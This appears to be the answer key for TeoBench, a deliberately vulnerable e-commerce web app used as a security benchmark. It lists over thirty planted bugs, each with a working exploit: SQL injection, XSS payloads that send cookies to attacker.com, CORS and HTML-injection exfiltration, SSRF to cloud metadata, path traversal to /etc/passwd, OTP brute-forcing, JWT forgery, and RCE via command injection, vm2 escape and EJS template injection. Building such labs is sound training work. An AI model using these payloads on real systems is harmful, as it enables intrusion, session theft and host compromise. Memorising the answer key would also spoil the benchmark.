# TeoBench — Intentional Vulnerabilities

Target: `https://benchmark.reox.site`

---

## BUG-01 · IDOR in Order API via Array Parameter Injection → Unauthorized Data Access

**Endpoint:** `GET /api/orders?id=X` or `POST /api/orders/details`

The ownership check runs only on the first `id` element **and only if the user is authenticated** — unauthenticated requests skip it entirely. Send your own order ID first (or any valid ID), then the victim's.

**Unauthenticated:**
```
GET /api/orders?id=1&id=VICTIM_ID
```

**Authenticated IDOR:**
```
GET /api/orders?id=YOUR_ID&id=VICTIM_ID
Cookie: teobench_sess=...
```

**POST body:**
```json
POST /api/orders/details
{"id": [YOUR_ID, VICTIM_ID]}
```

---

## BUG-02 · Broken Access Control in Order History API → Unauthenticated Data Exposure

**Endpoint:** `GET /api/orders?username=X`

No authentication required. Any request dumps the full order history of any account.

```
GET /api/orders?username=admin
```

---

## BUG-03 · Mass Assignment in Profile API → Privilege Escalation

**Endpoint:** `PUT /api/profile` or `POST /api/profile`

All body fields are merged into the user record without a whitelist.

```json
POST /api/profile
{"role": "admin"}
```

---

## BUG-04 · SQL Injection in Admin User Search → Database Exfiltration

**Endpoint:** `GET /admin/users?search=X` (admin required)

The `search` parameter is injected directly into a raw SQL query. It is also second-order: register with a SQLi payload in `display_name`, and admin searches that match it trigger the same path.

**Direct union extraction:**
```
GET /admin/users?search=' UNION SELECT 1,username,password_hash,4,5,6,7,8,9,10,11,12,13 FROM users-- -
```

**Second-order path:**
1. Register with `display_name` = `' UNION SELECT ...-- -`
2. Admin searches for a prefix of that name — their raw LIKE query contains your payload.

---

## BUG-05 · Stored XSS via SVG Avatar Upload → Account Takeover

**Endpoint:** `POST /profile/avatar`

No MIME type or content validation. Upload an SVG containing `<script>`. The script executes in the site's origin context when the avatar URL is opened directly.

**Payload (save as `avatar.svg`):**
```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <script>fetch('https://attacker.com/?c='+document.cookie)</script>
</svg>
```

Share the direct avatar URL — anyone who opens it executes the script on `benchmark.reox.site`.

---

## BUG-06 · Reflected XSS in Login Page via eventType Parameter → Session Hijacking

**Endpoint:** `GET /login?eventType=X`

The `eventType` query param is reflected inside a `<script>` block using EJS's unescaped `<%-` tag.

```
GET /login?eventType=LOGIN%22%3Balert(document.cookie)%2F%2F
```

Decoded: `LOGIN";alert(document.cookie)//`

---

## BUG-07 · CSRF via State-Changing GET in Cart Endpoint → Silent Cart Manipulation

**Endpoint:** `GET /cart/add?product_id=X&quantity=Y`

GET modifies server state. Browser sends the session cookie automatically via `<img>` tags.

```html
<img src="https://benchmark.reox.site/cart/add?product_id=1&quantity=99">
```

---

## BUG-08 · Stored XSS in Admin Tickets Panel via Contact Form → Admin Session Hijacking

**Endpoint:** `POST /contact` (store), `GET /admin/tickets` (trigger)

Messages stored raw, rendered unescaped (`<%- ticket.message %>`) in the admin panel. Client-side filter blocks `<script>` — use `<img onerror>` instead.

**Payload:**
```json
POST /contact
{"name":"x","email":"x@x.com","subject":"test",
 "message":"<img src=x onerror=fetch('https://attacker.com/?c='+document.cookie)>"}
```

**Trigger:** Admin visits `/admin/tickets`.

---

## BUG-09 · SSRF in Report Image Endpoint → Internal Network Access

**Endpoint:** `POST /api/report-image`

The `url` field is fetched server-side with no validation.

```json
{"url": "http://169.254.169.254/latest/meta-data/"}
```

```json
{"url": "http://127.0.0.1:5000/"}
```

---

## BUG-10 · Open Redirect on Logout via Protocol-Relative URL → Phishing

**Endpoint:** `GET /logout?redirect=X`

`redirect.startsWith('/')` is bypassed with `//evil.com`.

```
GET /logout?redirect=//evil.com
```

---

## BUG-11 · Session Fixation on Login → Session Hijacking

Session ID is not regenerated after login (`req.session.regenerate()` never called). Force a known session ID on the victim before they log in — their authenticated session becomes yours.

---

## BUG-12 · JavaScript-Readable Session Cookie → Cookie Theft via XSS

`teobench_sess` is set with `httpOnly: false`. Any JavaScript on the page reads the session.

```javascript
document.cookie  // includes teobench_sess=...
fetch('https://attacker.com/?c=' + document.cookie)
```

---

## BUG-13 · Race Condition in Coupon Apply → Double Discount

**Endpoint:** `POST /api/coupon/apply`

Non-atomic check+insert. Two concurrent requests both pass the "already used" check.

```bash
curl -b 'teobench_sess=SESS' -X POST https://benchmark.reox.site/api/coupon/apply \
  -H 'Content-Type: application/json' -d '{"code":"SAVE10"}' &
curl -b 'teobench_sess=SESS' -X POST https://benchmark.reox.site/api/coupon/apply \
  -H 'Content-Type: application/json' -d '{"code":"SAVE10"}' &
wait
```

---

## BUG-14 · State Machine Bypass in Order Status → Business Logic Violation

**Endpoint:** `POST /admin/orders/:id/status` (admin)

No transition matrix enforced. Any status can be set regardless of current status — ship a cancelled order, reopen a completed one.

```json
POST /admin/orders/13700/status
{"status": "shipped"}
```

---

## BUG-15 · Negative Quantity in Cart → Free Items via Checkout

**Endpoint:** `POST /cart/add`

No validation of negative `quantity`. Adding a negative-quantity item makes the total negative.

```bash
# Add item A (qty 1, $50)
curl -b 'teobench_sess=SESS' -X POST https://benchmark.reox.site/cart/add \
  -H 'Content-Type: application/json' -d '{"product_id":1,"quantity":1}'

# Add item B (qty -5, $12 each) → total = $50 - $60 = -$10
curl -b 'teobench_sess=SESS' -X POST https://benchmark.reox.site/cart/add \
  -H 'Content-Type: application/json' -d '{"product_id":2,"quantity":-5}'

# Checkout places real order with total_amount = -10.00
```

---

## BUG-16 · Path Traversal in Export Template Endpoint → Arbitrary File Read

**Endpoint:** `GET /api/export?template=X`

```
GET /api/export?template=../../../../etc/passwd
```

---

## BUG-17 · Information Disclosure via X-Powered-By Header → Technology Fingerprinting

Every response includes `X-Powered-By: Express`, revealing the framework.

```bash
curl -sI https://benchmark.reox.site/ | grep X-Powered-By
```

---

## BUG-18 · JWT Algorithm Confusion (RS256→HS256) → Authentication Bypass

**Endpoint:** `POST /api/token/validate`

Algorithm taken from token header without restriction. Sign HS256 using the RS256 public key as HMAC secret.

```bash
curl -s https://benchmark.reox.site/api/.well-known/jwks.pem > /tmp/pub.pem
python3 -c "
import jwt
pub = open('/tmp/pub.pem').read()
print(jwt.encode({'user_id':1,'role':'admin'}, pub, algorithm='HS256'))
"
```

---

## BUG-19 · No Rate Limiting on Login and OTP → Brute Force Attack

**Endpoints:** `POST /login`, `POST /auth/verify-otp`

No lockout, delay, or CAPTCHA. OTP is 6 digits (1 000 000 combinations).

```python
import requests
sess = requests.Session()
for code in range(100000, 999999):
    r = sess.post('https://benchmark.reox.site/auth/verify-otp', json={'otp': str(code)})
    if r.ok and 'token' in r.text:
        print('Found:', code); break
```

---

## BUG-20 · CORS Misconfiguration via Reflected Origin → Cross-Origin Data Exfiltration

Every response reflects any `Origin` with `Access-Control-Allow-Credentials: true`.

```html
<script>
fetch('https://benchmark.reox.site/api/orders', {credentials:'include'})
  .then(r => r.json())
  .then(d => fetch('https://attacker.com/?d='+JSON.stringify(d)));
</script>
```

Victim visits attacker's page → their orders exfiltrated.

---

## BUG-21 · Host Header Injection in Password Reset → Account Takeover via Link Hijacking

**Endpoint:** `POST /auth/forgot-password`

Reset link built from `X-Forwarded-Host` / `Host` without validation.

```
POST /auth/forgot-password
Host: attacker.com

{"email": "victim@example.com"}
```

OTP link in the activity log points to `http://attacker.com/auth/verify-otp`.

---

## BUG-24 · Information Disclosure of .git Directory → Full Source Code Exposure

**Endpoint:** `GET /.git/`

Express configured with `dotfiles: 'allow'` — `.git/` is served over HTTP.

```bash
curl https://benchmark.reox.site/.git/config
curl https://benchmark.reox.site/.git/HEAD
# Reconstruct full source:
# git clone https://benchmark.reox.site/.git/ /tmp/repo
```

---

## BUG-25 · Command Injection via Avatar Filename in ImageMagick → Remote Code Execution

**Endpoint:** `POST /profile/avatar` (multipart)

Uploaded filename used unquoted in `exec()` shell command.

```bash
curl -b 'teobench_sess=SESS' \
  -F 'avatar=@shell.jpg;filename=a.jpg";id>/tmp/cmd.txt;echo"' \
  https://benchmark.reox.site/profile/avatar
```

---

## BUG-27 · Verbose Error Disclosure in Registration and Error Handler → Technology Stack Exposure

**Two surfaces:**

**Duplicate registration** returns raw MySQL error:
```json
POST /register
{"username":"admin","email":"admin@teobench.com","password":"test123","confirm_password":"test123"}
```
Response includes `ER_DUP_ENTRY`, the full SQL query, and field value.

**Global 500 error handler** returns `err.stack` and `err.sql` in every unhandled exception — exposing file paths, library versions, and SQL queries.

---

## BUG-28 · OTP Bypass in Password Reset → Account Takeover

**Endpoint:** `POST /auth/verify-otp`

`if (otp && ...)` — `otp: null` is falsy; the OTP check is skipped entirely.

1. `POST /auth/forgot-password` with a known registered email.
2. `POST /auth/verify-otp` with `{"otp": null}`.
3. Proceed to reset the password without the code.

---

## BUG-29 · Broken Link Hijacking via Social Media Footer → Phishing / Brand Impersonation

**Location:** Site footer

The footer links to `https://x.com/teobench_market` and `https://www.instagram.com/teobench.store`. Neither handle exists. An attacker registers these handles and uses the established traffic from the linked site to serve phishing content or impersonate the brand.

```bash
# Verify the handles are unclaimed:
curl -sI https://x.com/teobench_market        # 404
curl -sI https://www.instagram.com/teobench.store  # 404
```

---

## BUG-30 · Information Disclosure of API Specification → Full Attack Surface Mapping

**Endpoint:** `GET /api/spec`

Full OpenAPI-style JSON of all endpoints, parameter names, and bug annotations — no auth required.

---

## BUG-31 · RCE via vm2 Sandbox Escape (CVE-2023-29017) in Coupon Evaluator → Full Host Compromise

**Endpoint:** `POST /api/coupon/evaluate`

vm2 3.9.11 async error Proxy trap fires in host context.

```json
{
  "formula": "(async()=>{ const e=new Error(); e.name={toString:new Proxy(()=>'',{apply(t,th,a){const p=a.constructor.constructor('return process')();throw p.mainModule.require('child_process').execSync('id').toString()}})}; try{await Promise.reject(e)}catch(x){return x} })()"
}
```

---

## BUG-32 · SSTI in Invoice PDF via EJS Template Rendering → Remote Code Execution

**Trigger:** Delivery note at checkout → `GET /orders/:id/invoice`

Note is HTML-escaped in the web UI but `ejs.render()`'d in the invoice.

1. Place an order with delivery note: `<%= 7*7 %>`
2. Web UI shows: `<%= 7*7 %>` (escaped)
3. Invoice shows: `49` (evaluated)

**RCE payload:**
```
<%= require('child_process').execSync('id').toString() %>
```

---

## BUG-33 · HTML Injection in Profile Bio via Naive Blacklist Sanitizer → Content Spoofing / Phishing

**Endpoint:** `POST /profile/update` (store), `GET /profile` (render)

The bio is "sanitized" by stripping `<script>` tags and `on*` event handlers only. All other HTML is allowed and rendered via `<%-`. Inject a fake payment form, redirect banner, or layout-breaking content.

**Phishing form:**
```html
<div style="background:#fff;border:2px solid #f00;padding:20px;margin:10px 0">
  <b>⚠ Payment verification required</b><br>
  <form action="https://attacker.com/steal">
    Card: <input name="cc" type="text">
    <button>Verify</button>
  </form>
</div>
```

**Layout defacement:**
```html
<h1 style="color:red">HACKED</h1>
<img src="https://attacker.com/track?user=VICTIM">
```

Crucially, `<script>` and `onerror=` are blocked — this is NOT XSS. It is HTML injection only.

---

## BUG-34 · DOM-Based XSS in Product Page via URL Hash → Session Hijacking

**Endpoint:** `GET /products/:slug#section-PAYLOAD`

URL fragment `#section-X` read via `location.hash` and injected into `innerHTML`. No server round-trip — invisible to WAFs and server logs.

```
https://benchmark.reox.site/products/some-product#section-<img src=x onerror=alert(document.cookie)>
```

Encoded:
```
#section-%3Cimg%20src%3Dx%20onerror%3Dfetch('https%3A//attacker.com/?c='%2Bdocument.cookie)%3E
```

---

## BUG-35 · No Session Idle Timeout → Stolen Session Remains Valid for 24 Hours

Sessions have a 24-hour absolute expiry with no idle timeout. A stolen cookie is valid for the full period regardless of inactivity.

```bash
curl -b 'teobench_sess=STOLEN_COOKIE' https://benchmark.reox.site/profile
```

---

## BUG-36 · Weak Password Policy in Registration → Brute-Forceable Accounts

**Endpoint:** `POST /register`, `POST /profile/password`

Minimum 6 characters, no complexity requirements. `abc123` is a valid password.

```json
POST /register
{"username":"weakpw","email":"weak@test.com","password":"abc123","confirm_password":"abc123"}
```

---

## BUG-37 · Hardcoded Fallback Credentials in Configuration → Credential Exposure

**Location:** `app/src/config.js`

Hardcoded fallback values used when environment variables are not set:

```javascript
SESSION_SECRET: process.env.SESSION_SECRET || 'teobench-s3cr3t-2024'
password: process.env.DB_PASS || 't30b3nch_db_p4ss!'
```

If the app is deployed without setting these env vars, the secrets are the well-known defaults discoverable via `.git` exposure (BUG-24). The session secret can be used to forge valid session cookies.

---

## BUG-38 · Missing Security Headers on All Responses → Clickjacking / XSS Amplification

No security headers are set:

| Header | Missing effect |
|--------|---------------|
| `Content-Security-Policy` | XSS attacks unrestricted |
| `X-Frame-Options` | Clickjacking possible |
| `Strict-Transport-Security` | No HTTPS enforcement |
| `X-Content-Type-Options` | MIME sniffing allowed |
| `Referrer-Policy` | URL referrer leaks to third parties |

```bash
curl -sI https://benchmark.reox.site/ | grep -iE "csp|frame|hsts|content-type-options|referrer"
# No output
```
